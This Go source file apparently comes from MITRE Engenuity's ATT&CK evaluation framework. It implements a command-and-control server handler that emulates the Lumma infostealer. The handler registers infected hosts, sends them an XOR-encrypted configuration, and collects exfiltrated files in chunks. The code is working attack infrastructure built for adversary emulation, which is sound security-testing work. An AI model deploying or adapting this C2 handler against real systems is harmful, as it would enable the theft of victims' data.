package lumma

import (
    "bytes"
    "context"
    "encoding/base64"
    "io"
    "io/ioutil"
    "net/http"
    "net/url"
    "os"
    "path/filepath"
    "regexp"
    "strconv"
    "strings"
    "time"
    
    "attackevals.mitre-engenuity.org/control_server/config"
    "attackevals.mitre-engenuity.org/control_server/handlers/base_handler"
    "attackevals.mitre-engenuity.org/control_server/handlers/handler_util"
    "attackevals.mitre-engenuity.org/control_server/handlers/handler_manager"
    "attackevals.mitre-engenuity.org/control_server/sslcerts"
    "attackevals.mitre-engenuity.org/control_server/util"
    
    "github.com/gorilla/mux"
)

const (
    SERVER_ERR_MSG = "Internal server error\n"
    SERVER_BAD_REQ_MSG = "Bad request\n"
    HANDLER_NAME = "lumma"
)

var (
    EXFIL_FILE_REGEX = regexp.MustCompile(`^file-(\d+)-(\d+)$`)
)

type LummaHandler struct {
    baseHandler *base_handler.BaseHandlerUtil
    wrappedFuncHandles *WrappedFuncHandles
    
    // to be initialized after init()
    server *http.Server
}

type WrappedFuncHandles struct {
    randBytesGetter handler_util.RandBytesGetter
}

// Factory method for creating the Lumma C2 handler
func LummaHandlerFactory(funcHandles *WrappedFuncHandles) *LummaHandler {
    baseHandler := base_handler.BaseHandlerFactory(HANDLER_NAME)

    return &LummaHandler{
        baseHandler: baseHandler,
        wrappedFuncHandles: funcHandles,
    }
}

// Creates and adds the Lumma C2 handler to the map of available C2 handlers.
func init() {
    // use production function wrappers
    wrappedFuncHandles := &WrappedFuncHandles{
        randBytesGetter: handler_util.GetRandomBytes,
    }
    handler_manager.RegisterAvailableHandler(LummaHandlerFactory(wrappedFuncHandles))
}

func (l *LummaHandler) GetName() string {
    return HANDLER_NAME
}

// StartHandler starts the C2 handler 
func (l *LummaHandler) StartHandler(restAddress string, configEntry config.HandlerConfigEntry) error {
    // process the information from the configuration entry and use it to initialize the remaining handler variables, if any
    
    // set the bind and REST API addresses for the base handler
    err := l.baseHandler.SetBindAddr(configEntry)
    if err != nil {
        return err
    }
    l.baseHandler.SetRestApiAddr(restAddress)
    l.baseHandler.HandlerLogInfo("Starting %s Handler to listen on %s", l.baseHandler.Name, l.baseHandler.BindAddr)
    
    // set the https bool to true/false
    https, ok := configEntry["https"]
    var useHTTPS bool
    if !ok {
        useHTTPS = false
    }
    useHTTPS, _ = https.(bool)
    
    // initialize URL router
    urlRouter := mux.NewRouter()

    // bind HTTP routes to their functions - these functions will handle things like sending the infostealer configuration and handling exfiltrated files
    urlRouter.HandleFunc("/api", l.HandleApi).Methods("POST")
    
    l.server = &http.Server{
        Addr:         l.baseHandler.BindAddr,
        WriteTimeout: time.Second * 15,
        ReadTimeout:  time.Second * 15,
        IdleTimeout:  time.Second * 60,
        Handler:      urlRouter,
    }
    
    if useHTTPS {
        l.baseHandler.HandlerLogInfo("Configured to use HTTPS")
        certFileVal, ok := configEntry["cert_file"]
        if !ok {
            certFileVal = ""
        }
        certFile, _ := certFileVal.(string)
        keyFileVal, ok := configEntry["key_file"]
        if !ok {
            keyFileVal = ""
        }
        keyFile, _ := keyFileVal.(string)

        needToGenCert := sslcerts.CheckCert(certFile, keyFile)
        if needToGenCert {
            certFile, keyFile = sslcerts.GenerateSSLcert("lumma", l.baseHandler.BindAddr)
        }
        l.baseHandler.HandlerLogInfo("%s HTTPS cert: %s.", HANDLER_NAME, certFile)
        l.baseHandler.HandlerLogInfo("%s HTTPS key: %s", HANDLER_NAME, keyFile)

        // start handler in goroutine so it doesn't block
        go func() {
            err := l.server.ListenAndServeTLS(certFile, keyFile)
            if err != nil && strings.TrimSpace(err.Error()) != "http: Server closed" {
                l.baseHandler.HandlerLogError("Failed to stop server: %s", err.Error())
            }
        }()
    } else {
        l.baseHandler.HandlerLogInfo("Configured to use HTTP")

        // start handler in goroutine so it doesn't block
        go func() {
            err := l.server.ListenAndServe()
            if err != nil && strings.TrimSpace(err.Error()) != "http: Server closed" {
                l.baseHandler.HandlerLogError("Failed to stop server: %s", err.Error())
            }
        }()
    }
    
    return nil
}

// StopHandler stops the C2 handler
func (l *LummaHandler) StopHandler() error {
    l.baseHandler.HandlerLogInfo("Stopping %s Handler", l.baseHandler.Name)
    emptyContext := context.Background()
    return l.server.Shutdown(emptyContext)
}

func (l *LummaHandler) HandleConfigRequest(w http.ResponseWriter, r *http.Request) {
    reqBody, err := ioutil.ReadAll(r.Body)
    if err != nil {
        l.baseHandler.HandlerLogError("Failed to read request body from %s: %s", r.RemoteAddr, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    postBodyFields := "/prefix?" + strings.Split(string(reqBody), "\n")[0] // need to add URL prefix for parsing to work properly
    parsedBody, err := url.Parse(postBodyFields)
    if err != nil {
        l.baseHandler.HandlerLogError("Failed to parse request body from %s: %s", r.RemoteAddr, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }

    bodyParams := parsedBody.Query()
    userId := bodyParams.Get("uid")
    
    // Check request params
    if len(userId) == 0 {
        l.baseHandler.HandlerLogWarning("Bad request body from %s: no uid value provided", r.RemoteAddr)
        w.WriteHeader(http.StatusBadRequest)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    if !l.baseHandler.HasImplantSession(userId) {
        l.baseHandler.HandlerLogInfo("Received first-time config request from infostealer user ID %s. Establishing session", userId)
        sessionData := map[string]string{"guid": userId}
        err = l.baseHandler.RegisterNewImplant(userId, sessionData)
        if err != nil {
            l.baseHandler.HandlerLogError("Failed to register session for infostealer user ID %s: %s", userId, err.Error())
            w.WriteHeader(http.StatusInternalServerError)
            w.Write([]byte(SERVER_ERR_MSG))
            return
        }
    } else {
        l.baseHandler.HandlerLogInfo("Config re-requested from %s", userId)
    }
    
    // Send config
    configPath := filepath.Join(util.ProjectRoot, "handlers", "lumma", "configs", userId) + ".json"
    configData, err := os.ReadFile(configPath)
    if err != nil {
        l.baseHandler.HandlerLogError("Failed to read config data from %s: %s", configPath, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    // generate random 4-byte XOR key, encrypt the config, and base64-encode it
    xor_key := l.wrappedFuncHandles.randBytesGetter(4)
    util.XorInPlace(configData, xor_key)
    combined := append(xor_key, configData...)
    encoded := base64.StdEncoding.EncodeToString(combined)
    
    l.baseHandler.HandlerLogInfo("Sending encrypted config to infostealer user ID %s", userId)
    w.Write([]byte(encoded))
}

func (l *LummaHandler) HandleExfilChunk(w http.ResponseWriter, r *http.Request) {
    mpReader, err := r.MultipartReader()
    if err != nil {
        l.baseHandler.HandlerLogError("Failed to get multipart reader for exfil request: %s", err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    for {
        formPart, err := mpReader.NextPart()
        if err == io.EOF {
            break
        }
        
        formName := formPart.FormName()
        fileName := formPart.FileName()
        if formName == "metadata" {
            headerBuf := new(bytes.Buffer)
            _, err := headerBuf.ReadFrom(formPart)
            if err != nil {
                l.baseHandler.HandlerLogError("Failed to read exfil request metadata: %s", err.Error())
                w.WriteHeader(http.StatusInternalServerError)
                w.Write([]byte(SERVER_ERR_MSG))
                return
            }
            metaDataFields := "/prefix?" + strings.Split(headerBuf.String(), "\n")[0] // need to add URL prefix for parsing to work properly
            parsedBody, err := url.Parse(metaDataFields)
            if err != nil {
                l.baseHandler.HandlerLogError("Failed to parse exfil metadata from %s: %s", r.RemoteAddr, err.Error())
                w.WriteHeader(http.StatusInternalServerError)
                w.Write([]byte(SERVER_ERR_MSG))
                return
            }

            bodyParams := parsedBody.Query()
            userId := bodyParams.Get("uid")
            pid := bodyParams.Get("pid")
            
            if len(userId) == 0 {
                l.baseHandler.HandlerLogWarning("Bad exfil request from %s: no uid value provided", r.RemoteAddr)
                w.WriteHeader(http.StatusBadRequest)
                w.Write([]byte(SERVER_BAD_REQ_MSG))
                return
            } else if len(pid) == 0 {
                l.baseHandler.HandlerLogWarning("Bad exfil request from %s: no pid value provided", r.RemoteAddr)
                w.WriteHeader(http.StatusBadRequest)
                w.Write([]byte(SERVER_BAD_REQ_MSG))
                return
            }
            
            l.baseHandler.HandlerLogInfo("Processing exfil request from %s", r.RemoteAddr)
        } else if len(formName) > 0 && len(fileName) > 0 {
            match := EXFIL_FILE_REGEX.FindStringSubmatch(formName)
            if match == nil {
                // Bad request
                l.baseHandler.HandlerLogError("Exfil request did not include proper form name: %s", formName)
                w.WriteHeader(http.StatusBadRequest)
                w.Write([]byte(SERVER_BAD_REQ_MSG))
                return
            }
            
            currChunkNum, err := strconv.Atoi(match[1])
            if err != nil {
                // Bad request
                l.baseHandler.HandlerLogError("Bad curr chunk num: %s", match[1])
                w.WriteHeader(http.StatusBadRequest)
                w.Write([]byte(SERVER_BAD_REQ_MSG))
                return
            }
            totalNumChunks, err := strconv.Atoi(match[2])
            if err != nil {
                // Bad request
                l.baseHandler.HandlerLogError("Bad total num chunks: %s", match[2])
                w.WriteHeader(http.StatusBadRequest)
                w.Write([]byte(SERVER_BAD_REQ_MSG))
                return
            }
            
            chunkBuf := new(bytes.Buffer)
            numRead, err := chunkBuf.ReadFrom(formPart)
            if err != nil {
                l.baseHandler.HandlerLogError("Failed to read chunk data: %s", err.Error())
                w.WriteHeader(http.StatusInternalServerError)
                w.Write([]byte(SERVER_ERR_MSG))
                return
            }
            
            l.baseHandler.HandlerLogDebug("Processing exfil chunk %d of %d for file %s (%d bytes)", currChunkNum, totalNumChunks, fileName, numRead)
            var uploadResp string
            if currChunkNum == 1 {
                uploadResp, err = l.baseHandler.SaveUploadedFile(fileName, chunkBuf.Bytes())
            } else {
                uploadResp, err = handler_util.ForwardFileUploadAppend(l.baseHandler.RestApiAddr, fileName, chunkBuf)
            }
            if err != nil {
                l.baseHandler.HandlerLogError("Failed to upload exfil chunk: %s", uploadResp)
                w.WriteHeader(http.StatusInternalServerError)
                w.Write([]byte(SERVER_ERR_MSG))
                return
            }
            l.baseHandler.HandlerLogDebug("Internal upload response: %s", uploadResp)
        } else {
            // Bad request
            l.baseHandler.HandlerLogError("Exfil request missing form or file name")
            w.WriteHeader(http.StatusBadRequest)
            w.Write([]byte(SERVER_BAD_REQ_MSG))
            return
        }
    }
    
    // return Ok
    w.Write([]byte("Ok"))
}

// Handle requests from infostealer
func (l *LummaHandler) HandleApi(w http.ResponseWriter, r *http.Request) { 
    // Determine request type based on content-type request header
    contentType := r.Header.Get("Content-Type")
    
    l.baseHandler.HandlerLogDebug("Handling API request from %s", r.RemoteAddr)
    
    if strings.ToLower(contentType) == "application/x-www-form-urlencoded" {
        // Config request
        l.HandleConfigRequest(w, r)
    } else if strings.HasPrefix(strings.ToLower(contentType), "multipart/form-data;") {
        // Handle exfil
        l.HandleExfilChunk(w, r)
    } else {
        l.baseHandler.HandlerLogError("Unsupported content type header for request: %s", contentType)
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
}


